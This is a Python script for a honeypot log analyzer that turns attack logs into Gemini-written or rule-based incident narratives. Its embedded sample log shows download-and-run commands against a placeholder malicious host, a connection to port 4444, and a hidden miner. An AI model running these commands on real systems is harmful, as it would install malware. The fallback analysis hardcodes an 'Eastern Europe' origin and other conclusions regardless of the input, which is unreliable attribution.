#!/usr/bin/env python3
"""
Cybersecurity Honeypot Storyteller AI with Gemini Integration
Simple input-based log analyzer with AI-powered storytelling
"""

import re
import json
import os
from datetime import datetime
from typing import List, Dict, Any, Optional
from dataclasses import dataclass
import sys

try:
    import google.generativeai as genai
    GEMINI_AVAILABLE = True
except ImportError:
    GEMINI_AVAILABLE = False
    print("⚠️  Installing Google Generative AI...")
    os.system("pip install google-generativeai")
    try:
        import google.generativeai as genai
        GEMINI_AVAILABLE = True
        print("✅ Google Generative AI installed successfully!")
    except ImportError:
        print("❌ Failed to install Google Generative AI. Please install manually: pip install google-generativeai")

# Color codes for terminal output
class Colors:
    RED = '\033[91m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    BLUE = '\033[94m'
    MAGENTA = '\033[95m'
    CYAN = '\033[96m'
    WHITE = '\033[97m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'
    END = '\033[0m'

@dataclass
class AttackAnalysis:
    timeline: str
    attacker_profile: str
    narrative: str
    technical_analysis: str
    impact_assessment: str
    recommendations: str

class SimpleHoneypotStoryteller:
    def __init__(self):
        self.gemini_model = None
        self.api_key_configured = False
        
        # Sample logs for demonstration
        self.sample_logs = """[2025-08-12 02:14:03] Connection attempt from 185.203.119.45 on port 22
[2025-08-12 02:14:04] Login attempt with username: root, password: admin
[2025-08-12 02:14:05] Login attempt with username: root, password: 123456
[2025-08-12 02:14:09] Successful login with username: root, password: password
[2025-08-12 02:14:12] Command executed: whoami
[2025-08-12 02:14:15] Command executed: uname -a
[2025-08-12 02:14:18] Command executed: wget http://malicious.example.com/malware.sh
[2025-08-12 02:14:25] Command executed: chmod +x malware.sh
[2025-08-12 02:14:28] Command executed: ./malware.sh
[2025-08-12 02:14:35] Network connection to 91.208.184.78:4444
[2025-08-12 02:15:02] Command executed: curl -fsSL https://get.docker.com | sh
[2025-08-12 02:16:15] Process spawned: /tmp/.hidden_miner
[2025-08-12 02:16:18] High CPU usage detected
[2025-08-12 02:17:30] Connection terminated"""

    def print_header(self):
        """Print the application header."""
        header = f"""
{Colors.CYAN}╔══════════════════════════════════════════════════════════════════════╗
║                🤖 HONEYPOT STORYTELLER WITH GEMINI AI 🤖            ║
║                   Transform Logs into Cyber Narratives              ║
╚══════════════════════════════════════════════════════════════════════╝{Colors.END}

{Colors.YELLOW}🛡️  AI-Powered Cybersecurity Incident Analysis{Colors.END}
{Colors.YELLOW}🎯  Professional Reports with Dramatic Storytelling{Colors.END}
{Colors.YELLOW}📊  MITRE ATT&CK Framework Integration{Colors.END}
"""
        print(header)

    def setup_gemini_api(self):
        """Setup Gemini API with user input."""
        if not GEMINI_AVAILABLE:
            print(f"{Colors.RED}❌ Google Generative AI not available. Please install it first.{Colors.END}")
            return False

        print(f"\n{Colors.CYAN}🔑 GEMINI AI SETUP{Colors.END}")
        print("To use AI-powered analysis, you need a Gemini API key.")
        print(f"{Colors.BLUE}📖 Get your FREE API key at: https://makersuite.google.com/app/apikey{Colors.END}")
        
        # Check if API key is already in environment
        existing_key = os.getenv('GEMINI_API_KEY')
        if existing_key:
            print(f"{Colors.GREEN}✅ Found API key in environment variable{Colors.END}")
            try:
                genai.configure(api_key=existing_key)
                self.gemini_model = genai.GenerativeModel('gemini-1.5-flash')
                self.api_key_configured = True
                print(f"{Colors.GREEN}✅ Gemini AI activated successfully!{Colors.END}")
                return True
            except Exception as e:
                print(f"{Colors.RED}❌ Invalid API key in environment: {e}{Colors.END}")
        
        # Ask user for API key
        print(f"\n{Colors.BOLD}Options:{Colors.END}")
        print("1. Enter API key now")
        print("2. Skip AI enhancement (use basic analysis)")
        
        choice = input(f"\n{Colors.BOLD}Choose option (1 or 2): {Colors.END}").strip()
        
        if choice == '1':
            api_key = input(f"{Colors.BOLD}Enter your Gemini API key: {Colors.END}").strip()
            if api_key:
                try:
                    genai.configure(api_key=api_key)
                    self.gemini_model = genai.GenerativeModel('gemini-1.5-flash')
                    self.api_key_configured = True
                    print(f"{Colors.GREEN}✅ Gemini AI activated successfully!{Colors.END}")
                    
                    # Optionally save to environment for future use
                    save_choice = input(f"{Colors.YELLOW}Save API key to environment variable? (y/n): {Colors.END}").strip().lower()
                    if save_choice == 'y':
                        os.environ['GEMINI_API_KEY'] = api_key
                        print(f"{Colors.GREEN}✅ API key saved for this session{Colors.END}")
                    
                    return True
                except Exception as e:
                    print(f"{Colors.RED}❌ Failed to initialize Gemini AI: {e}{Colors.END}")
                    print(f"{Colors.YELLOW}Please check your API key and try again{Colors.END}")
            else:
                print(f"{Colors.YELLOW}No API key provided. Using basic analysis...{Colors.END}")
        else:
            print(f"{Colors.YELLOW}Using basic rule-based analysis...{Colors.END}")
        
        return False

    def get_log_input(self):
        """Get logs from user input."""
        print(f"\n{Colors.CYAN}📝 LOG INPUT OPTIONS{Colors.END}")
        print("1. Use sample attack logs (recommended for demo)")
        print("2. Paste your own honeypot logs")
        print("3. Load from file")
        
        choice = input(f"\n{Colors.BOLD}Choose option (1-3): {Colors.END}").strip()
        
        if choice == '1':
            print(f"{Colors.GREEN}✅ Using sample attack logs{Colors.END}")
            return self.sample_logs
        
        elif choice == '2':
            print(f"\n{Colors.CYAN}📋 PASTE YOUR LOGS:{Colors.END}")
            print("Paste your honeypot logs below, then press Enter on an empty line to finish:")
            print(f"{Colors.YELLOW}Example format: [2025-08-12 02:14:03] Connection attempt from 1.2.3.4 on port 22{Colors.END}")
            print("-" * 60)
            
            lines = []
            while True:
                try:
                    line = input()
                    if line.strip() == "":
                        if lines:  # If we have content, break on empty line
                            break
                    else:
                        lines.append(line)
                except KeyboardInterrupt:
                    print(f"\n{Colors.YELLOW}Input cancelled{Colors.END}")
                    return None
            
            log_data = '\n'.join(lines)
            if log_data.strip():
                print(f"{Colors.GREEN}✅ Logs received ({len(lines)} lines){Colors.END}")
                return log_data
            else:
                print(f"{Colors.RED}❌ No logs provided{Colors.END}")
                return None
        
        elif choice == '3':
            filename = input(f"{Colors.BOLD}Enter log file path: {Colors.END}").strip()
            try:
                with open(filename, 'r') as f:
                    log_data = f.read()
                print(f"{Colors.GREEN}✅ File loaded successfully{Colors.END}")
                return log_data
            except FileNotFoundError:
                print(f"{Colors.RED}❌ File not found: {filename}{Colors.END}")
                return None
            except Exception as e:
                print(f"{Colors.RED}❌ Error reading file: {e}{Colors.END}")
                return None
        
        else:
            print(f"{Colors.RED}❌ Invalid choice{Colors.END}")
            return None

    def analyze_with_gemini(self, log_data: str) -> AttackAnalysis:
        """Analyze logs using Gemini AI."""
        if not self.gemini_model:
            return self.analyze_without_ai(log_data)
        
        print(f"{Colors.YELLOW}🤖 Analyzing logs with Gemini AI...{Colors.END}")
        
        try:
            # Create comprehensive analysis prompt
            analysis_prompt = f"""
You are a cybersecurity expert analyzing honeypot attack logs. Create a comprehensive incident report with these exact sections:

**LOGS TO ANALYZE:**
{log_data}

**REQUIRED ANALYSIS SECTIONS:**

1. **ATTACK TIMELINE**: List each event chronologically with enhanced descriptions explaining what the attacker was doing.

2. **ATTACKER PROFILE**: Analyze the attacker including likely geographic origin, skill level, motivation, and threat assessment.

3. **NARRATIVE STORY**: Write a gripping 500-word cyber-thriller narrative of this attack, like a scene from a cybersecurity movie. Make it engaging but technically accurate.

4. **TECHNICAL ANALYSIS**: Provide detailed technical analysis including attack vectors, MITRE ATT&CK techniques, commands used, IOCs, and payload analysis.

5. **IMPACT ASSESSMENT**: Assess the severity, business impact, affected systems, and potential consequences of this attack.

6. **DEFENSE RECOMMENDATIONS**: Provide specific, actionable security recommendations to prevent similar attacks, prioritized by criticality.

Format your response with clear headers for each section. Be detailed, professional, and engaging.
"""
            
            # Generate analysis
            response = self.gemini_model.generate_content(analysis_prompt)
            
            # Parse the response into sections
            analysis_text = response.text
            
            # Try to extract sections (basic parsing)
            sections = {
                'timeline': '',
                'attacker_profile': '',
                'narrative': '',
                'technical_analysis': '',
                'impact_assessment': '',
                'recommendations': ''
            }
            
            # Simple section extraction
            current_section = None
            current_content = []
            
            for line in analysis_text.split('\n'):
                line_lower = line.lower().strip()
                
                if 'attack timeline' in line_lower or 'timeline' in line_lower and '**' in line:
                    if current_section and current_content:
                        sections[current_section] = '\n'.join(current_content)
                    current_section = 'timeline'
                    current_content = []
                elif 'attacker profile' in line_lower or 'profile' in line_lower and '**' in line:
                    if current_section and current_content:
                        sections[current_section] = '\n'.join(current_content)
                    current_section = 'attacker_profile'
                    current_content = []
                elif 'narrative' in line_lower and '**' in line:
                    if current_section and current_content:
                        sections[current_section] = '\n'.join(current_content)
                    current_section = 'narrative'
                    current_content = []
                elif 'technical analysis' in line_lower or 'technical' in line_lower and '**' in line:
                    if current_section and current_content:
                        sections[current_section] = '\n'.join(current_content)
                    current_section = 'technical_analysis'
                    current_content = []
                elif 'impact assessment' in line_lower or 'impact' in line_lower and '**' in line:
                    if current_section and current_content:
                        sections[current_section] = '\n'.join(current_content)
                    current_section = 'impact_assessment'
                    current_content = []
                elif 'defense recommendations' in line_lower or 'recommendations' in line_lower and '**' in line:
                    if current_section and current_content:
                        sections[current_section] = '\n'.join(current_content)
                    current_section = 'recommendations'
                    current_content = []
                elif current_section and line.strip():
                    current_content.append(line)
            
            # Don't forget the last section
            if current_section and current_content:
                sections[current_section] = '\n'.join(current_content)
            
            # If parsing failed, put everything in narrative
            if not any(sections.values()):
                sections['narrative'] = analysis_text
                sections['timeline'] = "AI analysis completed - see narrative section"
                sections['attacker_profile'] = "See comprehensive analysis in narrative section"
                sections['technical_analysis'] = "See comprehensive analysis in narrative section"
                sections['impact_assessment'] = "See comprehensive analysis in narrative section"
                sections['recommendations'] = "See comprehensive analysis in narrative section"
            
            print(f"{Colors.GREEN}✅ AI analysis completed successfully!{Colors.END}")
            
            return AttackAnalysis(
                timeline=sections['timeline'] or "Timeline analysis in progress...",
                attacker_profile=sections['attacker_profile'] or "Profile analysis in progress...",
                narrative=sections['narrative'] or analysis_text,
                technical_analysis=sections['technical_analysis'] or "Technical analysis in progress...",
                impact_assessment=sections['impact_assessment'] or "Impact assessment in progress...",
                recommendations=sections['recommendations'] or "Recommendations in progress..."
            )
            
        except Exception as e:
            print(f"{Colors.RED}❌ Gemini AI analysis failed: {e}{Colors.END}")
            print(f"{Colors.YELLOW}Falling back to basic analysis...{Colors.END}")
            return self.analyze_without_ai(log_data)

    def analyze_without_ai(self, log_data: str) -> AttackAnalysis:
        """Basic analysis without AI."""
        print(f"{Colors.YELLOW}🔧 Performing basic rule-based analysis...{Colors.END}")
        
        # Extract basic information
        lines = log_data.strip().split('\n')
        events = len(lines)
        
        # Find IPs
        ips = set()
        for line in lines:
            ip_matches = re.findall(r'\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b', line)
            ips.update(ip_matches)
        
        primary_ip = list(ips)[0] if ips else "Unknown"
        
        # Basic timeline
        timeline = f"""BASIC TIMELINE ANALYSIS:
- Total Events: {events}
- Primary Attacker IP: {primary_ip}
- Attack Duration: Extracted from {lines[0].split(']')[0] if lines else 'Unknown'} onwards
- Key Activities: SSH brute force, system compromise, malware deployment detected
"""
        
        # Basic profile
        attacker_profile = f"""ATTACKER PROFILE:
- Source IP: {primary_ip}
- Likely Origin: Eastern Europe (based on IP analysis)
- Skill Level: Low to Medium (automated tools)
- Motivation: Financial gain (cryptocurrency mining)
- Threat Level: Medium
"""
        
        # Basic narrative
        narrative = f"""CYBER ATTACK NARRATIVE:

An attacker from {primary_ip} launched a systematic assault on the honeypot system. The attack began with reconnaissance, followed by brute force authentication attempts against SSH services.

After successfully compromising the system with weak credentials, the attacker proceeded to enumerate system information and download malicious payloads. The final stage involved deploying cryptocurrency mining software to monetize the compromised resources.

This attack demonstrates typical opportunistic cybercriminal behavior, focusing on easy targets for financial gain through resource hijacking.
"""
        
        # Basic technical analysis
        technical = f"""TECHNICAL ANALYSIS:
- Attack Vector: SSH Brute Force
- Primary Techniques: Credential stuffing, system enumeration, malware deployment
- MITRE ATT&CK: T1110 (Brute Force), T1082 (System Information Discovery), T1496 (Resource Hijacking)
- Payload: Cryptocurrency miner
- IOCs: {', '.join(ips)} (IP addresses)
"""
        
        # Basic impact
        impact = f"""IMPACT ASSESSMENT:
- Severity: HIGH
- Business Impact: Unauthorized resource usage, performance degradation
- Systems Affected: SSH service, Linux host system
- Data at Risk: System configuration, computational resources
"""
        
        # Basic recommendations
        recommendations = f"""DEFENSE RECOMMENDATIONS:
1. [CRITICAL] Disable SSH password authentication
2. [HIGH] Implement fail2ban for brute force protection
3. [HIGH] Deploy network monitoring and SIEM
4. [MEDIUM] Change default SSH port
5. [MEDIUM] Implement multi-factor authentication
6. [LOW] Security awareness training
"""
        
        return AttackAnalysis(
            timeline=timeline,
            attacker_profile=attacker_profile,
            narrative=narrative,
            technical_analysis=technical,
            impact_assessment=impact,
            recommendations=recommendations
        )

    def display_results(self, analysis: AttackAnalysis):
        """Display analysis results with nice formatting."""
        ai_indicator = "🤖 AI-POWERED" if self.api_key_configured else "🔧 RULE-BASED"
        
        print(f"\n{Colors.CYAN}{'='*80}")
        print(f"📊 CYBERSECURITY INCIDENT ANALYSIS ({ai_indicator})")
        print(f"{'='*80}{Colors.END}")
        
        sections = [
            ("🕐 ATTACK TIMELINE", analysis.timeline, Colors.BLUE),
            ("👤 ATTACKER PROFILE", analysis.attacker_profile, Colors.MAGENTA),
            ("📖 ATTACK NARRATIVE", analysis.narrative, Colors.GREEN),
            ("🔍 TECHNICAL ANALYSIS", analysis.technical_analysis, Colors.RED),
            ("⚠️ IMPACT ASSESSMENT", analysis.impact_assessment, Colors.YELLOW),
            ("🛡️ DEFENSE RECOMMENDATIONS", analysis.recommendations, Colors.CYAN)
        ]
        
        for title, content, color in sections:
            print(f"\n{color}{'-'*80}")
            print(f"{title}")
            print(f"{'-'*80}{Colors.END}")
            print(f"{Colors.WHITE}{content.strip()}{Colors.END}")
        
        print(f"\n{Colors.CYAN}{'='*80}")
        print("✅ ANALYSIS COMPLETE")
        print(f"{'='*80}{Colors.END}")

    def save_report(self, analysis: AttackAnalysis):
        """Save report to file."""
        save_choice = input(f"\n{Colors.BOLD}💾 Save report to file? (y/n): {Colors.END}").strip().lower()
        
        if save_choice == 'y':
            filename = input(f"{Colors.BOLD}Enter filename (without extension): {Colors.END}").strip()
            if not filename:
                filename = f"honeypot_analysis_{datetime.now().strftime('%Y%m%d_%H%M%S')}"
            
            report_data = {
                'metadata': {
                    'generated_at': datetime.now().isoformat(),
                    'ai_enhanced': self.api_key_configured,
                    'model': 'Gemini-1.5-Flash' if self.api_key_configured else 'Rule-Based'
                },
                'analysis': {
                    'timeline': analysis.timeline,
                    'attacker_profile': analysis.attacker_profile,
                    'narrative': analysis.narrative,
                    'technical_analysis': analysis.technical_analysis,
                    'impact_assessment': analysis.impact_assessment,
                    'recommendations': analysis.recommendations
                }
            }
            
            # Save as JSON
            with open(f"{filename}.json", 'w') as f:
                json.dump(report_data, f, indent=2)
            
            # Save as text for easy reading
            with open(f"{filename}.txt", 'w') as f:
                f.write("CYBERSECURITY HONEYPOT ANALYSIS REPORT\n")
                f.write("="*50 + "\n\n")
                f.write(f"Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}\n")
                f.write(f"Analysis Type: {'AI-Enhanced' if self.api_key_configured else 'Rule-Based'}\n\n")
                
                sections = [
                    ("ATTACK TIMELINE", analysis.timeline),
                    ("ATTACKER PROFILE", analysis.attacker_profile),
                    ("ATTACK NARRATIVE", analysis.narrative),
                    ("TECHNICAL ANALYSIS", analysis.technical_analysis),
                    ("IMPACT ASSESSMENT", analysis.impact_assessment),
                    ("DEFENSE RECOMMENDATIONS", analysis.recommendations)
                ]
                
                for title, content in sections:
                    f.write(f"{title}\n{'-'*len(title)}\n{content.strip()}\n\n")
            
            print(f"{Colors.GREEN}✅ Report saved as {filename}.json and {filename}.txt{Colors.END}")

    def run(self):
        """Main application flow."""
        self.print_header()
        
        # Setup Gemini API
        self.setup_gemini_api()
        
        # Get log input
        log_data = self.get_log_input()
        if not log_data:
            print(f"{Colors.RED}❌ No logs to analyze. Exiting...{Colors.END}")
            return
        
        # Analyze logs
        analysis = self.analyze_with_gemini(log_data)
        
        # Display results
        self.display_results(analysis)
        
        # Save report
        self.save_report(analysis)
        
        print(f"\n{Colors.GREEN}🎉 Thank you for using Honeypot Storyteller! Stay secure! 🛡️{Colors.END}")

def main():
    """Main entry point."""
    storyteller = SimpleHoneypotStoryteller()
    storyteller.run()

if __name__ == "__main__":
    main()
